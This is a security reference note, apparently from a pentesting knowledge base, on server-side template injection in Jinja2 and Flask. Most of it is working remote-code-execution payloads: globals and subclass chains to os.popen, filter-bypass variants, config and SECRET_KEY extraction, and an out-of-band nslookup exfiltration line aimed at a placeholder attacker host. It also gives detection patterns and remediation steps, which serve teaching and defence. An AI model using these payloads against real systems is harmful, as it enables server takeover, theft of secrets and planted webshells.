# SSTI in Jinja2

Jinja2 is the highest-value SSTI target in the Python ecosystem because a single evaluated expression gives an attacker a foothold in the CPython object graph, and from there a short, deterministic walk to `os.popen`.

> [!warning] Authorised use only
> Every payload on this page executes operating-system commands on the target server. Run them only against systems you own or have explicit written permission to test. On an authorised engagement prefer a harmless proof (`id`, `hostname`, an out-of-band DNS callback) over dropping a shell.

---

## Overview

Jinja2 powers Flask, Django when configured with the `jinja2` backend, Ansible, SaltStack, Pelican, and a long tail of internal report/e-mail renderers. The vulnerability is not in Jinja2 itself — it is in applications that build the *template source* out of user input instead of binding user input as *template data*.

```python
# VULNERABLE (Jinja2 / Flask): user input concatenated INTO the template string
from flask import request, render_template_string
name = request.args.get("name")
render_template_string("Hello " + name)        # input becomes template code

# SAFE: input passed as a context variable, template is a fixed string
render_template_string("Hello {{ name }}", name=name)
```

The same defect appears as `jinja2.Template(user_supplied).render()`, as an f-string that interpolates user data into a template file before rendering, and — outside web apps — as an Ansible variable or Salt pillar value that reaches a `{{ }}` context.

> [!note] Verified environment
> Every output shown below was reproduced locally on **Jinja2 3.1.6**, **Flask 3.1.3**, **CPython 3.13.14**. Subclass indexes and the exact rendered strings are environment-specific; the *techniques* are not.

---

## Syntax that proves evaluation

Jinja2 uses `{{ expression }}` for output and `{% statement %}` for control flow. Two probes separate "reflected" from "evaluated", and then separate Jinja2 from its PHP look-alike Twig:

```jinja2
{{7*7}}        {# -> 49        : the server evaluated an expression        #}
{{7*'7'}}      {# -> 7777777   : Python int * str repeats the string       #}
{{'a'~'b'}}    {# -> ab        : ~ is Jinja's concatenation operator       #}
```

`{{7*'7'}}` is the single most useful disambiguator in the whole SSTI decision flow: Python repeats the string (`7777777`), whereas Twig's PHP numeric coercion yields `49`. See [[Detecting-SSTI]] for the full flow.

If input lands *inside* an existing expression rather than in plaintext — a **code context** — you must break out first:

```http
GET /greet?name=}}{{7*7}}{{ HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

Hello 49
```

---

## Worked example — Flask, plaintext context

The vulnerable route:

```python
from flask import Flask, render_template_string, request

app = Flask(__name__)
app.config["SECRET_KEY"] = "s3cr3t-demo"

@app.route("/")
def index():
    return render_template_string("Hello " + request.args.get("name", ""))
```

Step 1 — confirm evaluation:

```http
GET /?name=%7B%7B7*7%7D%7D HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 8

Hello 49
```

Step 2 — non-destructive information disclosure before touching command execution. Flask injects a `config` global into every template context:

```http
GET /?name=%7B%7Bconfig%5B%27SECRET_KEY%27%5D%7D%7D HTTP/1.1
Host: target.example
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

Hello s3cr3t-demo
```

That value alone is often the whole finding: with `SECRET_KEY` you can forge Flask session cookies and pivot to authentication bypass without ever executing a command. `{{config.items()}}` dumps the full configuration including database URIs and third-party API keys.

Step 3 — enumerate what the context actually holds, instead of guessing:

```jinja2
{{ self._TemplateReference__context.keys()|list }}
```

On the app above this returns:

```text
['range', 'dict', 'lipsum', 'cycler', 'joiner', 'namespace', 'url_for',
 'get_flashed_messages', 'config', 'request', 'session', 'g']
```

The first six are Jinja2's own globals and are present in **every** Jinja2 render, Flask or not. The remainder are Flask's additions. Each one is a live Python object, and that is the entire attack.

---

## Object traversal to OS execution

There are two families of chain. Both end at the `os` module.

### Family A — the built-in globals shortcut (preferred)

`lipsum`, `cycler`, `joiner`, and `namespace` are Jinja2 globals defined inside `jinja2.utils` / `jinja2.runtime`, modules that themselves import `os`. Reading a function's `__globals__` (or a class's `__init__.__globals__`) hands you that module namespace directly — no enumeration, no index guessing:

```jinja2
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ lipsum.__globals__.os.popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
```

All five were verified to return the real `id` output. Note the asymmetry: `lipsum` is a *function*, so it exposes `__globals__` directly; `cycler`, `joiner`, and `namespace` are *classes*, so you must go through `__init__` first.

If `os` is not in the module's globals, go one level further to the builtins mapping and import it yourself:

```jinja2
{{ cycler.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

### Family B — the MRO / subclass walk (engine-agnostic)

This works even when no useful global is in scope, because it starts from a bare string literal:

```jinja2
{{ ''.__class__ }}                        {# <class 'str'>                #}
{{ ''.__class__.__mro__[1] }}             {# <class 'object'>             #}
{{ ''.__class__.__mro__[1].__subclasses__()|length }}   {# 347 here       #}
```

`object.__subclasses__()` lists every class loaded in the interpreter, so the exact list — and therefore any index — depends on the Python version and on which modules the app has imported. **Never hard-code an index from a write-up.** Enumerate first:

```jinja2
{{ ''.__class__.__mro__[1].__subclasses__()|map(attribute='__name__')|list|join(',') }}
```

Then select by name rather than by position, which is stable across targets:

```jinja2
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
{% if c.__name__ == 'catch_warnings' %}
{{ c.__init__.__globals__['__builtins__'].__import__('os').popen('id').read() }}
{% endif %}
{% endfor %}
```

Once you *have* enumerated, the positional form is shorter — on the verified environment `Popen` sat at index 346:

```jinja2
{{ ''.__class__.__mro__[1].__subclasses__()[346]('id',shell=True,stdout=-1).communicate()[0] }}
```

```text
b'uid=1001(labuser) gid=1001(labuser) groups=1001(labuser),...'
```

`stdout=-1` is `subprocess.PIPE`; the leading `b'` confirms you are reading raw bytes back through the template. `''.__class__.__base__` and `dict.__base__` reach the same `object` class and are useful when `__mro__` is filtered.

> [!tip] `os.system` is a trap in a reflected context
> `{% ... %}{{ c.__init__.__globals__['system']('id') }}` via the `_wrap_close` subclass renders `0` — `os.system` returns the exit status and writes command output to the *server's* stdout, not into the HTTP response. Always prefer `popen(...).read()` or `Popen(..., stdout=-1).communicate()` when you want output reflected back.

### Family C — Flask-specific chains

When Flask's globals are present, several one-liners avoid both families above:

```jinja2
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ url_for.__globals__.os.popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ get_flashed_messages.__globals__['current_app'].config }}
```

All four were verified against the Flask app above. `get_flashed_messages.__globals__['current_app'].config['SECRET_KEY']` is a good low-noise proof when you want the secret without spawning a process.

---

## Filter and character bypasses

Naive defences blocklist `_`, `.`, `[`, `]`, or the literal string `__class__`. Jinja2 offers enough indirection to defeat all of them.

**`|attr()` instead of the dot operator** — attribute access as a filter:

```jinja2
{{ lipsum|attr('__globals__')|attr('__getitem__')('os')|attr('popen')('id')|attr('read')() }}
```

**Hex escapes inside the string literal** — defeats a blocklist that greps for `__globals__` in the raw request, because Jinja2 decodes `\x5f` to `_` at parse time:

```jinja2
{{ lipsum|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('os')|attr('popen')('id')|attr('read')() }}
```

Verified working. The Flask variant from the original reference note works the same way:

```jinja2
{{ request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')() }}
```

**String concatenation** — splits a blocklisted token across two literals:

```jinja2
{{ ''['__cl'+'ass__'] }}                      {# -> <class 'str'>        #}
{{ request['__cl'+'ass__'] }}
{{ lipsum['__glo'+'bals__']['os']['popen']('id')['read']() }}
```

**Filter-built strings** — no `+` operator needed:

```jinja2
{{ (lipsum|attr(('__glo','bals__')|join))['os'].popen('whoami').read() }}   {# -> labuser #}
```

**`{% set %}` to stage values** — moves the blocked token out of the expression:

```jinja2
{% set a = 'os' %}{{ lipsum.__globals__[a].popen('id').read() }}
```

**Bracket subscripting throughout** replaces every `.`, as shown in the concatenation example. Combining bracket access, `|attr`, hex escapes, and `|join` covers essentially any character-level filter short of an allow-list.

> [!note] Out-of-range indexes fail silently
> `{{ ''.__class__.__mro__[1].__subclasses__()[404] }}` renders as an empty string, not an error — Jinja2 converts the `IndexError` into an `Undefined`. A blank response is therefore *not* evidence that the chain failed at the object level; test with `|length` first.

---

## Version and platform differences

| Difference | Effect on exploitation |
| --- | --- |
| Python 2 vs Python 3 | Python 2 targets need `''.__class__.__mro__[2]` (`str` → `basestring` → `object`); Python 3 uses `[1]`. `file` exists as a subclass only on Python 2, which makes arbitrary file read trivial there. |
| CPython minor version | `object.__subclasses__()` ordering and length change between releases (347 entries on the verified 3.13.14 host). Always enumerate by `__name__`. |
| Application imports | The subclass list also grows with whatever the app has imported, so it differs between two hosts running the same Python. |
| Jinja2 `Environment` vs `SandboxedEnvironment` | Under the sandbox, `lipsum.__globals__` raises `SecurityError: access to attribute '__globals__' of 'function' object is unsafe`, and `cycler.__init__` raises `SecurityError: access to attribute '__init__' of 'type' object is unsafe`. Every chain above is blocked at its first hop — see [[SSTI-Sandbox-Escapes]]. |
| Flask present or absent | `{{config}}` and `{{request}}` render as empty strings outside a Flask request context. An empty `{{config}}` means "not Flask", not "not exploitable" — fall back to Family A. |
| Ansible / SaltStack | Not a web target, but the same engine. Ansible exposes the `pipe` lookup (`{{ lookup('pipe','id') }}`), which executes a command by design; a user-controlled variable reaching a templated field is therefore equivalent to RCE on the control node. See the Ansible lookup-plugin documentation. |

---

## Impact

| Outcome | How it is reached | Typical severity |
| --- | --- | --- |
| Remote code execution as the web user | Any Family A/B/C chain ending in `popen`/`Popen` | Critical |
| Secret and configuration disclosure | `{{config}}`, `{{config.items()}}`, `current_app.config` | High — often enables session forgery |
| Flask session forgery | Leaked `SECRET_KEY` → resign a signed cookie as any user | High |
| Arbitrary file read/write | `__builtins__.open()` reached through `__globals__` | High |
| Internal network access | Outbound requests from the renderer; chains into [[Server-Side-Request-Forgery]] | Medium–High |
| Persistence | Writing a webshell into the document root via `popen` | Critical |

---

## Detection

**Offensive.** Send `{{7*7}}` and `{{7*'7'}}` into every reflected parameter, header, cookie, filename, and user-profile field. `49` plus `7777777` is a positive Jinja2 identification. Where output is not reflected, confirm out-of-band:

```jinja2
{{ lipsum.__globals__.os.popen('nslookup $(whoami).ATTACKER.oast.site').read() }}
```

**Defensive.** Instrument for the following:

- Application logs containing `jinja2.exceptions.TemplateSyntaxError`, `TemplateAssertionError`, `UndefinedError`, or a traceback frame in `jinja2/environment.py` — a parse error means user input reached the compiler.
- Request bodies, query strings, and headers containing `__class__`, `__mro__`, `__subclasses__`, `__globals__`, `__builtins__`, `__import__`, `lipsum`, `cycler`, `joiner`, or `self._TemplateReference__context`. Also match the hex-escaped forms `\x5f\x5f` and the `|attr(` filter, which have no legitimate use in user data.
- `SecurityError` events from `SandboxedEnvironment` — under a sandbox these are the highest-fidelity SSTI signal available, because a benign user never triggers one.
- Process telemetry: the Python web worker (`gunicorn`, `uwsgi`, `flask`) spawning `/bin/sh`, `sh -c`, `curl`, `wget`, `nslookup`, or `python -c`. A WSGI worker should have no child processes at all in most deployments.
- Egress DNS/HTTP from the app tier to newly seen domains — the standard blind-SSTI exfiltration channel.

Static analysis catches the root cause cheaply: grep the codebase for `render_template_string`, `Template(` with a non-literal argument, and any `+`, `%`, `.format()`, or f-string that builds a template string. See [[Detecting-SSTI]] for the engine-agnostic probe methodology.

---

## Remediation

1. **Never build template source from user input.** Pass values as bound context data: `render_template("greet.html", name=name)` or `render_template_string("Hello {{ name }}", name=name)`. This eliminates the class entirely and is the only complete fix.
2. **Treat `render_template_string` as a dangerous API.** Ban it in code review and add a lint rule; its only safe use is with a hard-coded literal template.
3. **If users must supply templates**, render them in `jinja2.sandbox.SandboxedEnvironment` (or `ImmutableSandboxedEnvironment` to also block mutation of passed-in objects). The sandbox blocks every chain on this page at its first hop, but it is a hardening layer, not a boundary — documented escapes exist, so combine it with items 4–6. See [[SSTI-Sandbox-Escapes]].
4. **Keep secrets out of the template context.** Do not put `SECRET_KEY`, database URIs, or API tokens on objects that templates can reach; load them from the environment at point of use so `{{config}}` yields nothing valuable.
5. **Run the renderer least-privileged and segmented.** A dedicated low-privilege UID, a read-only filesystem, no outbound egress except to declared dependencies, and no cloud instance-metadata reachability turn an RCE into a contained one.
6. **Disable debug mode in production.** Flask's debugger exposes an interactive console; combined with SSTI it removes any need for object-graph work at all.
7. **Turn on `autoescape`** — it does not prevent SSTI (the payload is evaluated, not rendered as HTML) but it removes the XSS that frequently accompanies a template-rendering bug.

---

## References

- [PortSwigger — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [Jinja2 documentation — Sandbox](https://jinja.palletsprojects.com/en/stable/sandbox/)
- [Jinja2 documentation — Global functions (`lipsum`, `cycler`, `joiner`, `namespace`)](https://jinja.palletsprojects.com/en/stable/templates/#list-of-global-functions)
- [Flask documentation — `render_template_string`](https://flask.palletsprojects.com/en/stable/api/#flask.render_template_string)
- [PayloadsAllTheThings — Server Side Template Injection (Jinja2)](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
- [CWE-1336: Improper Neutralization of Special Elements Used in a Template Engine](https://cwe.mitre.org/data/definitions/1336.html)
- [Ansible documentation — lookup plugins](https://docs.ansible.com/ansible/latest/plugins/lookup.html)

---

## Related

- [[Server-Side-Template-Injection(SSTI)]] — hub note covering the SSTI class, the engine landscape, and every note in this folder.
- [[Detecting-SSTI]] — the probe-and-fingerprint methodology that gets you to "this is Jinja2" in the first place.
- [[SSTI-in-Twig]] — the PHP engine that shares `{{ }}` delimiters and is separated from Jinja2 by the `{{7*'7'}}` probe.
- [[SSTI-Sandbox-Escapes]] — what to do when `SandboxedEnvironment` blocks every chain on this page.
- [[SSTI-Tooling]] — automating the Jinja2 detection and exploitation workflow with SSTImap and tplmap.
- [[Code-Injection]] — the parent class; SSTI is code injection through a template compiler.
- [[OS-Command-Injection]] — the alternative route to the same shell when no template engine is involved.
- [[Server-Side-Request-Forgery]] — a common pivot once you can make the renderer issue outbound requests.
- [[Burp-Suite]] — intercepting, encoding, and replaying the probes and payloads above.
